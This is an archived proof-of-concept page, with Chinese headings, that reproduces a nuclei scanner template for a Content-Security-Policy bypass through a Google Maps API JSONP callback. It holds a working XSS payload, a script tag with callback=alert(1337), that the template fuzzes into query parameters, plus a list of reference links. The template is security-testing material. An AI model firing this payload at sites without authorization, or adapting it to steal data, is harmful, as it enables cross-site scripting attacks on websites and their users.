---
title: 'google-maps-api-ssl-csp-bypass: Content-Security-Policy Bypass - Google Maps API SSL'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-maps-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-api-ssl-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/IjTQMEA5moK3RReEE2n2tjXy0eal6unX4bD1jHukI00HAG3x_M8qrnS6XNMZ3iC23tYZ1hGkt8_zW_V9TngiZlexlMxJnIOXDIQ74dHfuVfoTs81_FKOMGv4iSNOAXK0lz81JXo
references:
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://stackoverflow.com/questions/13228825/google-maps-api-script-does-load-due-to-content-security-policy
- https://content-security-policy.com/examples/google-maps/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://groups.google.com/g/google-maps-js-api-v3-notify/c/4gGaHt6nKj8
---

# google-maps-api-ssl-csp-bypass: Content-Security-Policy Bypass - Google Maps API SSL

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IjTQMEA5moK3RReEE2n2tjXy0eal6unX4bD1jHukI00HAG3x_M8qrnS6XNMZ3iC23tYZ1hGkt8_zW_V9TngiZlexlMxJnIOXDIQ74dHfuVfoTs81_FKOMGv4iSNOAXK0lz81JXo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-maps-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-api-ssl-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps API SSL
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps-api-ssl,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_api_ssl_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps-api-ssl.google.com/maps/api/js?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_api_ssl_csp_xss == true"
# digest: 4b0a00483046022100b27aa67652d0ca269f3ae0878d9a9594027aa8db072f0d1b93bc09bacd71191c0221008d12f5eb453ac95636056fdca3369adede39626ee97b99a0479902d5a5c15a4d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-api-ssl-csp-bypass-content-security-policy-bypass-google-maps-api-ssl.yaml`](../../pocs/2025/2025_google-maps-api-ssl-csp-bypass-content-security-policy-bypass-google-maps-api-ssl.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-api-ssl-csp-bypass.yaml
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://stackoverflow.com/questions/13228825/google-maps-api-script-does-load-due-to-content-security-policy
- https://content-security-policy.com/examples/google-maps/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://groups.google.com/g/google-maps-js-api-v3-notify/c/4gGaHt6nKj8
